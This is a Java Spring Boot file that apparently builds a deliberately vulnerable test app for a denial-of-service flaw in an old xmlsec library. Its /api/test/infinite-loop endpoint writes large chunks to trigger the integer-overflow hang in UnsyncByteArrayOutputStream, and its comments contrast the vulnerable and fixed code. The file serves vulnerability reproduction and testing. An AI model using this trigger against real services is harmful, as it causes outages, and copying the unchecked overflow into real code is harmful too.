package com.vuln;

import org.springframework.boot.SpringApplication;
import org.springframework.boot.autoconfigure.SpringBootApplication;
import org.springframework.web.bind.annotation.*;

import org.apache.xml.security.utils.UnsyncByteArrayOutputStream;

import java.util.*;
import java.util.concurrent.*;

@SpringBootApplication
@RestController
public class VulnerableXmlSecApp {

    @GetMapping("/api/health")
    public Map<String, Object> health() {
        Map<String, Object> result = new LinkedHashMap<>();
        result.put("status", "healthy");
        result.put("vulnerability", "CVE-2013-5823");
        result.put("package", "org.apache.santuario:xmlsec 1.5.2");
        result.put("class", "org.apache.xml.security.utils.UnsyncByteArrayOutputStream");
        result.put("function", "expandSize / write");
        result.put("java_version", System.getProperty("java.version"));
        return result;
    }

    /**
     * Test 1: Verify UnsyncByteArrayOutputStream exists and is functional.
     * Writes moderate data to show the class works normally.
     */
    @GetMapping("/api/test/basic-write")
    public Map<String, Object> testBasicWrite() {
        Map<String, Object> result = new LinkedHashMap<>();
        try {
            UnsyncByteArrayOutputStream baos = new UnsyncByteArrayOutputStream();
            byte[] chunk = new byte[1024];
            Arrays.fill(chunk, (byte) 'A');
            for (int i = 0; i < 100; i++) {
                baos.write(chunk);
            }
            byte[] output = baos.toByteArray();
            result.put("success", true);
            result.put("bytes_written", 100 * 1024);
            result.put("output_size", output.length);
            result.put("class_used", "org.apache.xml.security.utils.UnsyncByteArrayOutputStream");
            result.put("initial_buffer_size", 8192);
        } catch (Exception e) {
            result.put("success", false);
            result.put("error", e.getClass().getName() + ": " + e.getMessage());
        }
        return result;
    }

    /**
     * Test 2: Verify the expandSize behavior - the vulnerable <<2 growth.
     * Writes increasing data to trigger buffer expansion and measures growth.
     */
    @GetMapping("/api/test/expand-behavior")
    public Map<String, Object> testExpandBehavior() {
        Map<String, Object> result = new LinkedHashMap<>();
        try {
            UnsyncByteArrayOutputStream baos = new UnsyncByteArrayOutputStream();
            // Write chunks to trigger multiple expand calls
            // Initial: 8192, after <<2: 32768, 131072, 524288, 2097152, 8388608
            List<Map<String, Object>> growthSteps = new ArrayList<>();
            byte[] chunk = new byte[8192]; // Match initial buffer size
            Arrays.fill(chunk, (byte) 'X');

            for (int i = 0; i < 10; i++) {
                long before = Runtime.getRuntime().totalMemory() - Runtime.getRuntime().freeMemory();
                baos.write(chunk);
                long after = Runtime.getRuntime().totalMemory() - Runtime.getRuntime().freeMemory();
                Map<String, Object> step = new LinkedHashMap<>();
                step.put("iteration", i);
                step.put("total_written", (i + 1) * 8192);
                step.put("memory_delta_bytes", after - before);
                growthSteps.add(step);
            }

            result.put("success", true);
            result.put("growth_steps", growthSteps);
            result.put("growth_factor", "<<2 (quadruple) - vulnerable to integer overflow");
            result.put("class_used", "org.apache.xml.security.utils.UnsyncByteArrayOutputStream");
        } catch (Exception e) {
            result.put("success", false);
            result.put("error", e.getClass().getName() + ": " + e.getMessage());
        }
        return result;
    }

    /**
     * Test 3: Trigger the infinite loop via large write.
     * Writes data in 64MB chunks until expandSize overflows.
     * Uses a thread with timeout to detect the hang.
     * Buffer growth: 8192 → 32768 → ... → 536870912 → OVERFLOW (infinite loop)
     */
    @GetMapping("/api/test/infinite-loop")
    public Map<String, Object> testInfiniteLoop(
            @RequestParam(defaultValue = "5") int timeoutSec) {
        Map<String, Object> result = new LinkedHashMap<>();
        result.put("test", "infinite_loop_via_expandSize_overflow");
        result.put("mechanism", "expandSize uses <<2 growth, overflows int to negative, while(newPos > newSize) never terminates");

        ExecutorService executor = Executors.newSingleThreadExecutor();
        long startTime = System.nanoTime();
        int[] chunkCount = {0};

        Future<?> future = executor.submit(() -> {
            try {
                UnsyncByteArrayOutputStream baos = new UnsyncByteArrayOutputStream();
                byte[] chunk = new byte[64 * 1024 * 1024]; // 64 MB chunks
                // Need ~9 chunks (576MB) to trigger overflow
                // 8192 → 32768 → 131072 → 524288 → 2097152 → 8388608 → 33554432 → 134217728 → 536870912 → OVERFLOW
                for (int i = 0; i < 12; i++) {
                    System.out.println("[VULN-TEST] Writing chunk " + i + " (~" + ((i + 1) * 64) + " MB total)");
                    baos.write(chunk);
                    chunkCount[0] = i + 1;
                }
            } catch (OutOfMemoryError e) {
                System.out.println("[VULN-TEST] OOM at chunk " + chunkCount[0] + ": " + e.getMessage());
                throw e;
            }
        });

        try {
            future.get(timeoutSec, TimeUnit.SECONDS);
            long elapsed = (System.nanoTime() - startTime) / 1_000_000;
            result.put("completed", true);
            result.put("elapsed_ms", elapsed);
            result.put("chunks_written", chunkCount[0]);
            result.put("vulnerability_triggered", false);
            result.put("note", "Write completed without hang - may need more data or OOM occurred first");
        } catch (TimeoutException e) {
            long elapsed = (System.nanoTime() - startTime) / 1_000_000;
            future.cancel(true);
            result.put("completed", false);
            result.put("timeout", true);
            result.put("elapsed_ms", elapsed);
            result.put("chunks_written", chunkCount[0]);
            result.put("vulnerability_triggered", true);
            result.put("detail", "Thread stuck in UnsyncByteArrayOutputStream.expandSize() - integer overflow caused infinite loop");
            result.put("status", "VULNERABLE");
        } catch (ExecutionException e) {
            long elapsed = (System.nanoTime() - startTime) / 1_000_000;
            Throwable cause = e.getCause();
            result.put("completed", false);
            result.put("elapsed_ms", elapsed);
            result.put("chunks_written", chunkCount[0]);
            if (cause instanceof OutOfMemoryError) {
                result.put("oom", true);
                result.put("note", "OOM before reaching overflow threshold - increase -Xmx");
            } else {
                result.put("error", cause.getClass().getName() + ": " + cause.getMessage());
            }
        } catch (InterruptedException e) {
            result.put("interrupted", true);
        } finally {
            executor.shutdownNow();
        }

        return result;
    }

    /**
     * Test 4: Demonstrate the write() integer overflow (pos + length).
     * The fix adds: if ((Integer.MAX_VALUE - pos) < arg0.length) throw OOM
     * Without fix, pos + arg0.length silently overflows to negative.
     */
    @GetMapping("/api/test/write-overflow")
    public Map<String, Object> testWriteOverflow() {
        Map<String, Object> result = new LinkedHashMap<>();
        result.put("test", "write_method_pos_overflow");
        result.put("mechanism", "pos + arg0.length can overflow int to negative, bypassing expandSize or passing bad value");

        try {
            // Show that UnsyncByteArrayOutputStream lacks the overflow check
            // Fixed version adds: if ((Integer.MAX_VALUE - pos) < arg0.length) throw OOM
            result.put("vulnerable_code", "int newPos = pos + arg0.length; // no overflow check");
            result.put("fixed_code", "if ((Integer.MAX_VALUE - pos) < arg0.length) throw new OutOfMemoryError();");
            result.put("class", "org.apache.xml.security.utils.UnsyncByteArrayOutputStream");
            result.put("methods_affected", Arrays.asList("write(byte[])", "write(byte[],int,int)", "write(int)"));

            // Demonstrate the class is usable and the <<2 growth factor
            UnsyncByteArrayOutputStream baos = new UnsyncByteArrayOutputStream();
            baos.write(new byte[8192]); // triggers first expand
            baos.write(new byte[32768]); // triggers second expand
            byte[] data = baos.toByteArray();
            result.put("proof_class_works", true);
            result.put("output_size", data.length);
            result.put("success", true);
        } catch (Exception e) {
            result.put("success", false);
            result.put("error", e.getClass().getName() + ": " + e.getMessage());
        }
        return result;
    }

    public static void main(String[] args) {
        // Initialize Apache XML Security
        org.apache.xml.security.Init.init();
        System.out.println("[*] Starting vulnerable xmlsec application");
        System.out.println("[*] CVE-2013-5823: UnsyncByteArrayOutputStream infinite loop DoS");
        System.out.println("[*] Package: org.apache.santuario:xmlsec 1.5.2");
        System.out.println("[*] Vulnerable class: org.apache.xml.security.utils.UnsyncByteArrayOutputStream");
        System.out.println("[*] Java version: " + System.getProperty("java.version"));
        SpringApplication.run(VulnerableXmlSecApp.class, args);
    }
}
